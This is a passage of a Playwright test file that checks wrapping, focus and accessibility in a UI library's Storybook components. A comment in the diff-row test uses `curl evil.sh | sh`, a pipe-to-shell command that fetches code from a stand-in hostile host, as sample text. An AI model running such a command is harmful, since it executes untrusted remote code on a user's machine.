  await page.evaluate(() => document.fonts.ready);
  const column = (await bubble.locator('xpath=..').boundingBox())!;
  const b = (await bubble.boundingBox())!;
  expect(b.width).toBeLessThanOrEqual(column.width * 0.8 + 0.5);
  // Aligned to the end of the column.
  expect(Math.abs(b.x + b.width - (column.x + column.width))).toBeLessThanOrEqual(0.5);
  // Wrapped, not painted outside the box: nothing overflows it, and it took more than one line.
  expect(await bubble.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  expect(b.height).toBeGreaterThan(60);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
});

// CodeBlock in a real browser (Review Focus 1, 3 and 5; code-block.test.tsx fakes the layout in jsdom). A bounded block
// caps at 20rem and scrolls down; while it overflows it is one Tab stop, and the keyboard reaches its last line. The text
// is one node, so the last line is found by scroll position, never by getByText.
const codeBlock = (page: Page): Locator => page.locator('#storybook-root pre');
// Two frames: the block measures itself after its render and again when its ResizeObserver reports.
const twoFrames = (page: Page): Promise<void> =>
  page.evaluate(() => new Promise<void>((done) => requestAnimationFrame(() => requestAnimationFrame(() => done()))));

test('components-codeblock--bounded-long caps at 20rem and scrolls; the keyboard reaches its last line', async ({ page }) => {
  await page.goto('/iframe.html?id=components-codeblock--bounded-long&viewMode=story');
  const pre = codeBlock(page);
  await pre.waitFor();
  await page.evaluate(() => document.fonts.ready);
  expect((await pre.boundingBox())!.height).toBeLessThanOrEqual(320.5);
  expect(await pre.evaluate((n) => n.scrollHeight > n.clientHeight)).toBe(true);
  await expect(pre).toHaveAttribute('tabindex', '0');
  await page.keyboard.press('Tab');
  await expect(pre).toBeFocused();
  await page.keyboard.press('End');
  await expect.poll(() => pre.evaluate((n) => n.scrollTop)).toBeGreaterThan(0);
  await expect.poll(() => pre.evaluate((n) => n.scrollTop + n.clientHeight >= n.scrollHeight - 1)).toBe(true);
  const atEnd = await pre.evaluate((n) => {
    n.scrollTop = n.scrollHeight;
    return n.scrollTop + n.clientHeight >= n.scrollHeight - 1;
  });
  expect(atEnd).toBe(true);
});

// A focused block that stops overflowing keeps its Tab stop until focus leaves it. Dropping the tabindex of the focused
// element sends focus to <body>, which TASK-427 treats as a consent bug. Here the block stops overflowing because its cap
// is lifted (the column grew), and its ResizeObserver reports.
test('components-codeblock--bounded-long keeps focus when it stops overflowing, and drops its Tab stop once focus leaves', async ({ page }) => {
  await page.goto('/iframe.html?id=components-codeblock--bounded-long&viewMode=story');
  const pre = codeBlock(page);
  await pre.waitFor();
  await page.evaluate(() => document.fonts.ready);
  await expect(pre).toHaveAttribute('tabindex', '0');
  await page.keyboard.press('Tab');
  await expect(pre).toBeFocused();
  await pre.evaluate((n) => {
    n.style.maxHeight = 'none';
  });
  await expect.poll(() => pre.evaluate((n) => n.scrollHeight <= n.clientHeight)).toBe(true);
  await twoFrames(page);
  await expect(pre).toBeFocused();
  await expect(pre).toHaveAttribute('tabindex', '0');
  await pre.evaluate((n) => n.blur());
  await expect(pre).not.toHaveAttribute('tabindex');
});

test('components-codeblock--bounded-short fits, so it is no Tab stop', async ({ page }) => {
  await page.goto('/iframe.html?id=components-codeblock--bounded-short&viewMode=story');
  const pre = codeBlock(page);
  await pre.waitFor();
  await page.evaluate(() => document.fonts.ready);
  await twoFrames(page);
  expect(await pre.evaluate((n) => n.scrollHeight <= n.clientHeight)).toBe(true);
  expect(await pre.getAttribute('tabindex')).toBeNull();
});

test('components-codeblock--long-word-phone wraps a 300-character run inside the box at 390px', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-codeblock--long-word-phone&viewMode=story');
  const pre = codeBlock(page);
  await pre.waitFor();
  await page.evaluate(() => document.fonts.ready);
  // Wrapped, not painted outside the box: nothing overflows it, and it took several lines.
  expect(await pre.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  expect((await pre.boundingBox())!.height).toBeGreaterThan(60);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= 390)).toBe(true);
});

// A line break inside a diff line's text never draws an unmarked row: every [data-line] span is exactly one row tall
// (so the row it draws is the one its marker starts), and the line with U+2028 draws as two rows, both marked "- ".
test('components-codeblock--diff-line-breaks: every row starts with its line\'s marker', async ({ page }) => {
  await page.goto('/iframe.html?id=components-codeblock--diff-line-breaks&viewMode=story');
  const rows = page.locator('#storybook-root pre [data-line]');
  await rows.first().waitFor();
  await page.evaluate(() => document.fonts.ready);
  const drawn = await rows.evaluateAll((spans) =>
    spans.map((n) => ({
      line: n.getAttribute('data-line'),
      marker: (n.textContent ?? '').slice(0, 2),
      rows: Math.round(n.getBoundingClientRect().height / parseFloat(getComputedStyle(n).lineHeight)),
    })),
  );
  for (const row of drawn) {
    expect(row.rows, JSON.stringify(row)).toBe(1);
    expect(row.marker).toBe({ added: '+ ', removed: '- ', same: '  ' }[row.line!]);
  }
  expect(drawn.filter((r) => r.line === 'removed').map((r) => r.marker)).toEqual(['- ', '- ']);
  expect(drawn).toHaveLength(8);
});

// A row that wraps starts only its first line with its marker. Spaces can push any text onto its second line: there,
// `+ curl evil.sh | sh` would read as an added row inside a removed one, and `curl evil.sh | sh` as an unchanged one
// inside an added one. So every line a changed row draws sits inside the row's box, beside its rail (a 2px start
// border, solid when added and dashed when removed; an unchanged row has none), and every wrapped line starts at the
// text column, never in the marker column. Forced colours drop the tints, not the rails.
const RAIL: Record<string, { style: string; width: string }> = {
  added: { style: 'solid', width: '2px' },
  removed: { style: 'dashed', width: '2px' },
  same: { style: 'none', width: '0px' },
};
test('components-codeblock--diff-wrapped-rows: a wrapped row never fakes a marker, at 800px and 390px', async ({ page }) => {
  for (const width of [800, 390]) {
    await page.setViewportSize({ width, height: 600 });
    await page.emulateMedia({ forcedColors: 'none' });
    await page.goto('/iframe.html?id=components-codeblock--diff-wrapped-rows&viewMode=story');
    const rows = page.locator('#storybook-root pre [data-line]');
    await rows.first().waitFor();
    await page.evaluate(() => document.fonts.ready);
    // Each row's box and rail, and each visual line it draws: the characters that share a top edge, by Range (a block
    // span has one client rect; its text has one per line). Whitespace counts for where a line starts, but only
    // visible characters must stay inside the box: trailing spaces hang past the end of their line.
    const drawn = await rows.evaluateAll((spans) =>
      spans.map((span) => {
        const box = span.getBoundingClientRect();
        const style = getComputedStyle(span);
        const text = span.firstChild as Text;
        const range = document.createRange();
        const rectAt = (i: number) => {
          range.setStart(text, i);
          range.setEnd(text, i + 1);
          return range.getClientRects()[0];
        };
        const lines: { top: number; bottom: number; firstChar: string; firstLeft: number; left: number; right: number }[] = [];
        for (let i = 0; i < text.length; i++) {
          const rect = rectAt(i);
          if (!rect) continue;
          let line = lines.find((l) => Math.abs(l.top - rect.top) < 1);
          if (!line) {
            line = { top: rect.top, bottom: rect.bottom, firstChar: text.data[i]!, firstLeft: rect.left, left: Infinity, right: -Infinity };
            lines.push(line);
          }
          if (text.data[i]!.trim() !== '') {
            line.left = Math.min(line.left, rect.left);
            line.right = Math.max(line.right, rect.right);
          }
        }
        return {
          kind: span.getAttribute('data-line')!,
          text: text.data.slice(0, 24),
          rail: { style: style.borderInlineStartStyle, width: style.borderInlineStartWidth },
          box: { left: box.left + parseFloat(style.borderInlineStartWidth), right: box.right, top: box.top, bottom: box.bottom },
          // Where the text starts: the end of the two-character marker, on the row's first line. (Not the third
          // character's left edge: a long word after the marker can start on the second line.)
          textColumn: rectAt(1)!.right,
          lines,
        };
      }),
    );
    // Soft: one run reports every row and line that breaks the rule, not just the first.
    for (const row of drawn) {
      const label = `${row.kind} row "${row.text}" at ${width}px`;
      expect.soft(row.rail, label).toEqual(RAIL[row.kind]);
      for (const [n, line] of row.lines.entries()) {
        const at = `${label}, line ${n + 1}`;
        // Beside the rail, top to bottom: no line of the row is drawn outside its box.
        expect.soft(line.top, at).toBeGreaterThanOrEqual(row.box.top - 0.5);
        expect.soft(line.bottom, at).toBeLessThanOrEqual(row.box.bottom + 0.5);
        expect.soft(line.left, at).toBeGreaterThanOrEqual(row.box.left - 0.5);
        expect.soft(line.right, at).toBeLessThanOrEqual(row.box.right + 0.5);
        // A wrapped line hangs under the text: nothing it draws sits in the marker column.
        if (n > 0) expect.soft(line.firstLeft, `${at} starts at the text column`).toBeGreaterThanOrEqual(row.textColumn - 0.5);
      }
    }
    // Every row's text starts in one column: an unchanged row pads the 2px its missing rail would take.
    const columns = drawn.map((row) => row.textColumn);
    expect(Math.max(...columns) - Math.min(...columns), `text columns at ${width}px`).toBeLessThanOrEqual(0.5);
    // Not vacuous: every row but the short unchanged one wrapped, and the removed row's second line starts with `+`.
    expect(drawn.map((row) => row.lines.length > 1), `wrapped at ${width}px`).toEqual([true, true, false, true, true]);
    expect(drawn[1]!.lines[1]!.firstChar).toBe('+');

    // Forced colours (Windows High Contrast) repaint the tints and the text; the rails keep their style, in a system
    // colour.
    await page.emulateMedia({ forcedColors: 'active' });
    const forced = await rows.evaluateAll((spans) =>
      spans.map((span) => {
        const style = getComputedStyle(span);
        return { kind: span.getAttribute('data-line')!, style: style.borderInlineStartStyle, width: style.borderInlineStartWidth, colour: style.borderInlineStartColor };
      }),
    );
    for (const rail of forced) {
      expect({ style: rail.style, width: rail.width }, `${rail.kind} under forced colours`).toEqual(RAIL[rail.kind]);
      if (rail.kind !== 'same') expect(rail.colour, `${rail.kind} under forced colours`).not.toMatch(/^rgba\(.*, 0\)$|^transparent$/);
    }
  }
});

// A bundle review's file header (BundleDiffView's composition): a StatusBadge shrinks in a flex row, so beside a long
// path it would lose its word. The row wraps instead: the status stays whole, and the path wraps inside the row.
test('components-codeblock--diff-in-inset keeps the status whole beside a 120-character path, at 800px and 390px', async ({ page }) => {
  for (const width of [800, 390]) {
    await page.setViewportSize({ width, height: 600 });
    await page.goto('/iframe.html?id=components-codeblock--diff-in-inset&viewMode=story');
    const path = page.locator('#storybook-root code');
    await path.waitFor();
    await page.evaluate(() => document.fonts.ready);
    const status = page.locator('#storybook-root span[title="modified"]');
    expect(await status.evaluate((n) => n.scrollWidth <= n.clientWidth), `status at ${width}px`).toBe(true);
    expect(await path.evaluate((n) => n.scrollWidth <= n.clientWidth), `path at ${width}px`).toBe(true);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), `page at ${width}px`).toBe(true);
  }
});

// Disclosure from the keyboard (Review Focus 5): Tab reaches the summary, which shows the outline ring, and Enter and
// Space each toggle it.
test('components-disclosure--closed: Tab reaches the summary, Enter and Space toggle it, and the ring shows', async ({ page }) => {
  await page.goto('/iframe.html?id=components-disclosure--closed&viewMode=story');
  const button = page.getByRole('button', { name: 'Read a file, ran 2 commands' });
  await button.waitFor();
  await expect(button).toHaveAttribute('aria-expanded', 'false');
  await page.keyboard.press('Tab');
  await expect(button).toBeFocused();
  expect((await paint(button)).outline).not.toBe('none');
  await page.keyboard.press('Enter');
  await expect(button).toHaveAttribute('aria-expanded', 'true');
  await expect(page.getByText('git status --short')).toBeVisible();
  await page.keyboard.press('Space');
  await expect(button).toHaveAttribute('aria-expanded', 'false');
  await expect(page.getByText('git status --short')).toHaveCount(0);
});

// Review Focus 1 at 390px: a 300-character run with no break opportunity, in the summary and inside, wraps (nothing
// is cut: every box holds its text and took several lines), and the page never scrolls sideways.
test('components-disclosure--long-phone: a 300-character word wraps inside 390px', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-disclosure--long-phone&viewMode=story');
  // The play function opens it.
  const button = page.locator('#storybook-root [aria-expanded="true"]');
  await button.waitFor();
  await page.evaluate(() => document.fonts.ready);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= 390)).toBe(true);
  const box = (await button.boundingBox())!;
  expect(box.x + box.width).toBeLessThanOrEqual(390.5);
  expect(await button.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  expect(box.height).toBeGreaterThan(60);
  const code = page.locator('#storybook-root code');
  const inside = (await code.boundingBox())!;
  expect(inside.x + inside.width).toBeLessThanOrEqual(390.5);
  expect(await code.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  expect(inside.height).toBeGreaterThan(60);
});

// Popover from the keyboard and the pointer (S7b-5 Review Focus 3): Tab reaches the trigger, which shows the outline
// ring; Enter and Space open it and move focus into the dialog; Escape closes it back to the trigger; a click outside
// closes it and leaves focus where the click put it.
test('components-popover--closed: Tab, Enter, Escape, Space and a click outside', async ({ page }) => {
  await page.goto('/iframe.html?id=components-popover--closed&viewMode=story');
  const button = page.getByRole('button', { name: 'What Linear says it does' });
  await button.waitFor();
  const dialog = page.getByRole('dialog', { name: 'What Linear says it does' });
  const focusIsInDialog = () => dialog.evaluate((d) => d.contains(document.activeElement));
  await expect(button).toHaveAttribute('aria-expanded', 'false');
  await expect(page.getByRole('dialog')).toHaveCount(0);

  await page.keyboard.press('Tab');
  await expect(button).toBeFocused();
  expect((await paint(button)).outline).not.toBe('none');

  await page.keyboard.press('Enter');
  await expect(dialog).toBeVisible();
  await expect(button).toHaveAttribute('aria-expanded', 'true');
  await expect.poll(focusIsInDialog).toBe(true);

  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(button).toBeFocused();
  await expect(button).toHaveAttribute('aria-expanded', 'false');

  await page.keyboard.press('Space');
  await expect(dialog).toBeVisible();
  await expect(button).toHaveAttribute('aria-expanded', 'true');
  await expect.poll(focusIsInDialog).toBe(true);

  // Radix's dismissable layer starts listening for an outside pointerdown from a setTimeout(0) queued when the dialog
  // mounts (so the click that opened it can't close it). On a loaded runner the click below could land before that
  // timer ran and close nothing (main CI, 2026-12-12). The dialog's mount effects have run (focus is inside it), so a
  // setTimeout(0) queued now runs after Radix's: once it resolves, the listener is there.
  await page.evaluate(() => new Promise((resolve) => setTimeout(resolve, 0)));
  // The page's far corner: nothing there but the page.
  const { width, height } = page.viewportSize()!;
  await page.mouse.click(width - 2, height - 2);
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(button).toHaveAttribute('aria-expanded', 'false');
  // The click has already put focus on the page, and Radix would give it back to the trigger from a setTimeout(0). That
  // timer is queued in the task that removed the dialog: the outside pointerdown commits through flushSync, and React
  // runs a sync commit's effect cleanups before it returns. So a setTimeout(0) queued now runs after it, and any refocus
  // has landed before focus is checked.
  await page.evaluate(() => new Promise((resolve) => setTimeout(resolve, 0)));
  await expect(button).not.toBeFocused();
  expect(await page.evaluate(() => document.activeElement === document.body)).toBe(true);
});

// A popover with nothing focusable inside (a description: text only). Radix's focus scope loops Tab inside the dialog,
// non-modal as it is, so Tab and Shift+Tab move nothing and close nothing: focus stays in the dialog. Escape is the way
// out, back to the trigger. The same as the shadcn popover it replaces, which runs the same Radix code.
test('components-popover--closed: Tab and Shift+Tab stay in a text-only dialog, and Escape is the way out', async ({ page }) => {
  await page.goto('/iframe.html?id=components-popover--closed&viewMode=story');
  const button = page.getByRole('button', { name: 'What Linear says it does' });
  await button.waitFor();
  const dialog = page.getByRole('dialog', { name: 'What Linear says it does' });
  const focusIsInDialog = () => dialog.evaluate((d) => d.contains(document.activeElement));

  await page.keyboard.press('Tab');
  await expect(button).toBeFocused();
  await page.keyboard.press('Enter');
  await expect(dialog).toBeVisible();
  await expect.poll(focusIsInDialog).toBe(true);

  for (const key of ['Tab', 'Tab', 'Shift+Tab', 'Shift+Tab']) {
    await page.keyboard.press(key);
    expect(await focusIsInDialog(), `focus after ${key}`).toBe(true);
    await expect(dialog).toBeVisible();
    await expect(button).toHaveAttribute('aria-expanded', 'true');
  }

  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(button).toBeFocused();
  await expect(button).toHaveAttribute('aria-expanded', 'false');
});

// S7b-5 Review Focus 1: a 60-character name with no break in it wraps inside the trigger at 390px, the open dialog and a
// 120-character run in it stay on screen with nothing cut (each box holds its text and took several lines), and the
// page never scrolls sideways. Reopened at 320px (WCAG 1.4.10 reflow), the dialog still fits.
test('components-popover--long-token: wraps at 390 and stays on screen at 320', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-popover--long-token&viewMode=story');
  // The play function opens it.
  const dialog = page.getByRole('dialog', { name: /^What QuarterlyFinance/ });
  await dialog.waitFor();
  await page.evaluate(() => document.fonts.ready);
  const button = page.getByRole('button', { name: /^What QuarterlyFinance/ });
  const run = dialog.getByText(/^eyJ/);
  const pageFits = () => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth);
  const holdsItsText = (el: Locator) => el.evaluate((n) => n.scrollWidth <= n.clientWidth);
  const onScreen = async (width: number) => {
    const box = (await dialog.boundingBox())!;
    expect(box.x).toBeGreaterThanOrEqual(-0.5);
    expect(box.x + box.width).toBeLessThanOrEqual(width + 0.5);
  };

  expect(await pageFits()).toBe(true);
  expect(await holdsItsText(button)).toBe(true);
  // One line or two sit on the 44px touch floor (two 18px meta lines and 4px of padding above and below are 44px), and
  // three lines are 62px. 50 sits between them, with room for rounding: a trigger that reaches it has wrapped to three
  // lines or more, and a truncated one stays at 44.
  expect((await button.boundingBox())!.height).toBeGreaterThanOrEqual(50);
  await onScreen(390);
  expect(await holdsItsText(dialog)).toBe(true);
  expect(await holdsItsText(run)).toBe(true);
  expect((await run.boundingBox())!.height).toBeGreaterThan(40);

  await page.setViewportSize({ width: 320, height: 700 });
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await button.click();
  await dialog.waitFor();
  expect(await pageFits()).toBe(true);
  expect(await holdsItsText(button)).toBe(true);
  await onScreen(320);
  expect(await holdsItsText(dialog)).toBe(true);
  expect(await holdsItsText(run)).toBe(true);
});

// S6b-4 M7: the anchored form with the default returnFocus. Escape from the field inside returns focus to the trigger,
// in a real browser, where Radix's document listener closes it before anything inside the dialog sees the key.
test('components-popover--anchored: Escape from inside returns focus to the trigger', async ({ page }) => {
  await page.goto('/iframe.html?id=components-popover--anchored&viewMode=story');
  // The play function opens it.
  const dialog = page.getByRole('dialog', { name: 'Finish date' });
  await dialog.waitFor();
  const trigger = page.getByRole('button', { name: 'Nov 14' });
  await expect(trigger).toHaveAttribute('aria-expanded', 'true');
  const field = page.getByLabel('Finish by');
  await expect(field).toBeFocused();
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(trigger).toHaveAttribute('aria-expanded', 'false');
  await expect(trigger).toBeFocused();
});

// S6b-4 M4: on a 360px phone the default sheet (the narrow width, 360px) is capped at the sheet-wide width, so a strip
// of the page still shows beside it to tap. Its own Close is there too.
test('components-workspacepage--aside-sheet: at 360px a strip of the page shows beside the sheet', async ({ page }) => {
  await page.setViewportSize({ width: 360, height: 640 });
  await page.goto('/iframe.html?id=components-workspacepage--aside-sheet&viewMode=story');
  const sheet = page.getByRole('dialog', { name: 'Memory panel' });
  await sheet.waitFor();
  const box = (await sheet.boundingBox())!;
  expect(box.x + box.width).toBeLessThanOrEqual(360.5);
  expect(box.x).toBeGreaterThanOrEqual(23.5);
  await expect(sheet.getByRole('button', { name: 'Close' })).toBeVisible();
});

// S6b-4 Review Focus 5: the anchored form holding one radio per agent (TaskForm's agent chip). On a short screen it
// scrolls inside its height cap, never past the viewport, and Done at its end is reached by scrolling the dialog, not the
// page. At 320px it still fits across.
test('components-popover--anchored-long-list: a long list scrolls inside the cap on a short screen, and fits 320px', async ({ page }) => {
  await page.setViewportSize({ width: 320, height: 480 });
  await page.goto('/iframe.html?id=components-popover--anchored-long-list&viewMode=story');
  // The play function opens it.
  const dialog = page.getByRole('dialog', { name: 'Agent' });
  await dialog.waitFor();
  const box = (await dialog.boundingBox())!;
  expect(box.x).toBeGreaterThanOrEqual(-0.5);
  expect(box.x + box.width).toBeLessThanOrEqual(320.5);
  expect(box.y + box.height).toBeLessThanOrEqual(480.5);
  expect(await dialog.evaluate((d) => d.scrollHeight > d.clientHeight)).toBe(true);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  const done = dialog.getByRole('button', { name: 'Done' });
  await done.scrollIntoViewIfNeeded();
  await expect(done).toBeInViewport();
  expect(await dialog.evaluate((d) => d.scrollTop)).toBeGreaterThan(0);
});

// Text working (Review Focus 3): while something is in progress, a band in the text's colours sweeps across the words.
// The glyph fill is transparent and the gradient is clipped to the text, so the moving band is what draws them.
test('components-text--working: the band sweeps, and the words are painted through it', async ({ page }) => {
  const s = await working(page);
  expect(s.animationName).toBe('ax-working');
  expect(s.fill).toBe(TRANSPARENT);
  expect(s.backgroundImage).toContain('linear-gradient');
  expect([s.backgroundClip, s.webkitBackgroundClip]).toContain('text');
});

// The gradient is twice the width of the box it paints, so that box has to be the words. A Text is a block paragraph
// (or, in a flex column such as Message's body, a stretched item) far wider than "Thinking…": a band sized to it would
// cross the words for a moment in each sweep, and the rest of the time they'd look plain. So the band is painted on an
// inline box around the words.
test('components-text--working: the band is sized to the words, not to the paragraph around them', async ({ page }) => {
  await page.goto('/iframe.html?id=components-text--working&viewMode=story');
  await page.getByText('Thinking…').waitFor();
  await page.evaluate(() => document.fonts.ready);
  const m = await page.evaluate(() => {
    const animations = document.getAnimations();
    const band = (animations[0]?.effect as KeyframeEffect | null | undefined)?.target;
    const paragraph = document.querySelector('#storybook-root p')!;
    const words = document.createRange();
    words.selectNodeContents(paragraph);
    return {
      animations: animations.length,
      band: band?.getBoundingClientRect().width ?? 0,
      paragraph: paragraph.getBoundingClientRect().width,
      words: words.getBoundingClientRect().width,
    };
  });
  expect(m.animations).toBe(1);
  // The case that matters: the paragraph is many times wider than its words.
  expect(m.paragraph).toBeGreaterThan(m.words * 4);
  expect(m.band).toBeGreaterThan(0);
  expect(m.band).toBeLessThanOrEqual(m.words + 1);
});

// With reduced motion nothing moves, and nothing is painted through the words: they are the plain muted text, drawn in
// their own colour.
test('components-text--working: reduced motion shows plain muted text', async ({ page }) => {
  await page.emulateMedia({ reducedMotion: 'reduce' });
  const s = await working(page);
  expect(s.treated).toBe(true);
  expect(s.animationName).toBe('none');
  expect(s.backgroundImage).toBe('none');
  expect(s.fill).toBe(s.color);
  expect(s.fill).not.toBe(TRANSPARENT);
});

// S6b-1: a dialog taller and wider than a 390px phone. The dialog (padding and border included) sits inside the screen,
// the title and the buttons stay on it, and the body scrolls between them.
test('components-formdialog--long-body stays inside a 390px phone screen, its body scrolling', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-formdialog--long-body&viewMode=story');
  const dialog = page.getByRole('dialog');
  await dialog.waitFor();
  const box = (await dialog.boundingBox())!;
  expect(box.x).toBeGreaterThanOrEqual(0);
  expect(box.y).toBeGreaterThanOrEqual(0);
  expect(box.x + box.width).toBeLessThanOrEqual(390);
  expect(box.y + box.height).toBeLessThanOrEqual(600);
  for (const part of [page.getByRole('heading'), page.getByRole('button', { name: 'Cancel' }), page.getByRole('button', { name: 'Approve' })]) {
    const b = (await part.boundingBox())!;
    expect(b.y).toBeGreaterThanOrEqual(box.y);
    expect(b.y + b.height).toBeLessThanOrEqual(box.y + box.height);
    expect(b.x + b.width).toBeLessThanOrEqual(390);
  }
  // The region holding the description and the body overflows, so it scrolls and is a Tab stop.
  const region = page.getByText('Read what this skill does').locator('xpath=..');
  expect(await region.evaluate((n) => n.scrollHeight > n.clientHeight)).toBe(true);
  await expect(region).toHaveAttribute('tabindex', '0');
});

// S6b-2, WCAG 2.4.11: the page frame's scroll-padding-bottom keeps a focused field clear of the sticky SaveBar, as its
// scroll-padding-top keeps it clear of the sticky header. At 390px the header scrolls away; the bar still fits on one
// line there, so a 280px window checks a bar that has wrapped to two (its buttons on a line below the words).
async function tabNeverUnderTheBar(page: Page) {
  const bar = page.locator('[data-part="save-bar"]');
  const header = page.locator('header').filter({ has: page.getByRole('heading', { level: 1 }) });
  const fields = page.getByRole('textbox');
  const count = await fields.count();
  expect(count).toBe(12);
  await fields.first().focus();
  for (let i = 0; i < count; i++) {
    if (i > 0) await page.keyboard.press('Tab');
    const field = fields.nth(i);
    await expect(field).toBeFocused();
    const f = (await field.boundingBox())!;
    const b = (await bar.boundingBox())!;
    const h = (await header.boundingBox())!;
    expect(f.y + f.height, `field ${i + 1}'s bottom against the bar's top`).toBeLessThanOrEqual(b.y + 1);
    expect(f.y, `field ${i + 1}'s top against the header's bottom`).toBeGreaterThanOrEqual(h.y + h.height - 1);
  }
}

for (const [story, viewport] of [
  ['in-settings-page', DESKTOP],
  ['in-settings-page-phone', PHONE],
] as const) {
  test(`components-savebar--${story}: a field Tab reaches is never under the bar`, async ({ page }) => {
    await page.setViewportSize(viewport);
    await page.goto(`/iframe.html?id=components-savebar--${story}&viewMode=story`);
    await page.locator('[data-part="save-bar"]').waitFor();
    await tabNeverUnderTheBar(page);
  });
}

test('components-savebar--in-settings-page-phone: at 280px the bar wraps to two lines, and a field Tab reaches is still never under it', async ({ page }) => {
  await page.setViewportSize({ width: 280, height: 600 });
  await page.goto('/iframe.html?id=components-savebar--in-settings-page-phone&viewMode=story');
  const bar = page.locator('[data-part="save-bar"]');
  await bar.waitFor();
  const words = (await bar.getByText('Unsaved changes').boundingBox())!;
  const discard = (await bar.getByRole('button', { name: 'Discard' }).boundingBox())!;
  expect(discard.y, 'the buttons sit on a line below the words').toBeGreaterThanOrEqual(words.y + words.height);
  await tabNeverUnderTheBar(page);
});

test('components-savebar--in-settings-page: Discard from the keyboard puts focus back on the field', async ({ page }) => {
  await page.setViewportSize(DESKTOP);
  await page.goto('/iframe.html?id=components-savebar--in-settings-page&viewMode=story');
  const bar = page.locator('[data-part="save-bar"]');
  await bar.waitFor();
  const last = page.getByRole('textbox', { name: 'Notes for admins' });
  await last.focus();
  await page.keyboard.press('Tab');
  await expect(page.getByRole('button', { name: 'Discard' })).toBeFocused();
  await page.keyboard.press('Enter');
  await expect(bar).toHaveCount(0);
  await expect(page.getByRole('textbox', { name: 'Workspace name' })).toHaveValue('Value 1');
  await expect(last).toBeFocused();
});

test('components-savebar--confirm-on-save: after the confirm, the bar is gone and focus is back on the field', async ({ page }) => {
  await page.setViewportSize(DESKTOP);
  await page.goto('/iframe.html?id=components-savebar--confirm-on-save&viewMode=story');
  const bar = page.locator('[data-part="save-bar"]');
  await bar.waitFor();
  const field = page.getByRole('textbox', { name: 'Workspace name' });
  await field.focus();
  await page.keyboard.press('Tab');
  await page.keyboard.press('Tab');
  await expect(bar.getByRole('button', { name: 'Save' })).toBeFocused();
  await page.keyboard.press('Enter');
  const dialog = page.getByRole('dialog', { name: 'Save these changes?' });
  // A ConfirmAction opens on Cancel: Tab to the confirm.
  await expect(dialog.getByRole('button', { name: 'Cancel' })).toBeFocused();
  await page.keyboard.press('Tab');
  await expect(dialog.getByRole('button', { name: 'Save' })).toBeFocused();
  await page.keyboard.press('Enter');
  await expect(dialog).toHaveCount(0);
  await expect(bar).toHaveCount(0);
  await expect(field).toBeFocused();
  await expect(field).toHaveValue('Canopy Labs (new)');
});

// One page width: every page type in the app frame puts its header, body and footer on the same left and right edges, so
// nothing moves sideways between pages. The list page is the reference.
const EDGE_STORIES = ['detail', 'settings-story', 'settings-with-nav', 'workspace', 'chat'] as const;
for (const width of [1440, 1024, 768, 390]) {
  test(`page edges: every page type shares one column at ${width}px`, async ({ page }) => {
    await page.setViewportSize({ width, height: 900 });
    const edges = async (story: string) => {
      await page.goto(`/iframe.html?id=components-pageedges--${story}&viewMode=story`);
      await page.locator('[data-edge="body"]').waitFor();
      const measure = async (selector: string) => {
        const box = (await page.locator(selector).boundingBox())!;
        return { left: box.x, right: box.x + box.width };
      };
      return {
        header: await measure('main header'),
        body: await measure('[data-edge="body"]'),
        footer: (await page.locator('[data-edge="footer"]').count()) > 0 ? await measure('[data-edge="footer"]') : null,
      };
    };
    const { header: want, body } = await edges('list');
    expect(body).toEqual(want);
    if (width === 1440) expect(want.right - want.left).toBe(900);
    // The phone layout: no sidebar, and a 16px gutter each side.
    if (width === 390) expect(want.right - want.left).toBe(358);
    for (const story of EDGE_STORIES) {
      // Callers show the section menu only from lg up.
      if (story === 'settings-with-nav' && width < 1024) continue;
      const got = await edges(story);
      for (const [part, box] of Object.entries(got)) {
        if (box === null) continue;
        // The section menu sits at the column's left; the body starts beside it.
        if (!(story === 'settings-with-nav' && part === 'body'))
          expect.soft(Math.abs(box.left - want.left), `${story} ${part}: left`).toBeLessThanOrEqual(0.5);
        expect.soft(Math.abs(box.right - want.right), `${story} ${part}: right`).toBeLessThanOrEqual(0.5);
      }
      // Whatever scrolls inside main (a thread, a page body), not only main, which just clips.
      const sideways = await page.locator('main').evaluate((main) =>
        Math.max(
          ...[main, ...main.querySelectorAll('*')]
            .filter((el) => getComputedStyle(el).overflowX !== 'visible')
            .map((el) => el.scrollWidth - el.clientWidth),
        ),
      );
      expect.soft(sideways, `${story}: sideways scroll`).toBeLessThanOrEqual(0);
    }
  });
}

// ---- Lining up. With no boxes around things, the eye runs down their left edges. ----

/** Where an icon's drawing starts: its box is wider than what is drawn in it. */
const inkLeft = (el: Locator): Promise<number> =>
  el.locator('svg').evaluate((svg) => Math.min(...[...svg.children].map((shape) => shape.getBoundingClientRect().left)));
/** Where an element's own words start and end. */
const words = (el: Locator): Promise<{ left: number; right: number; top: number; bottom: number }> =>
  el.evaluate((node) => {
    const range = document.createRange();
    range.selectNodeContents(node);
    const { left, right, top, bottom } = range.getBoundingClientRect();
    return { left, right, top, bottom };
  });

for (const [story, width] of [
  ['link-back-status-and-actions', 1440],
  ['long-title-and-status-phone', 390],
] as const) {
  test(`components-detailpage--${story}: the back link's arrow starts where the page's words do`, async ({ page }) => {
    await page.setViewportSize({ width, height: 900 });
    await page.goto(`/iframe.html?id=components-detailpage--${story}&viewMode=story`);
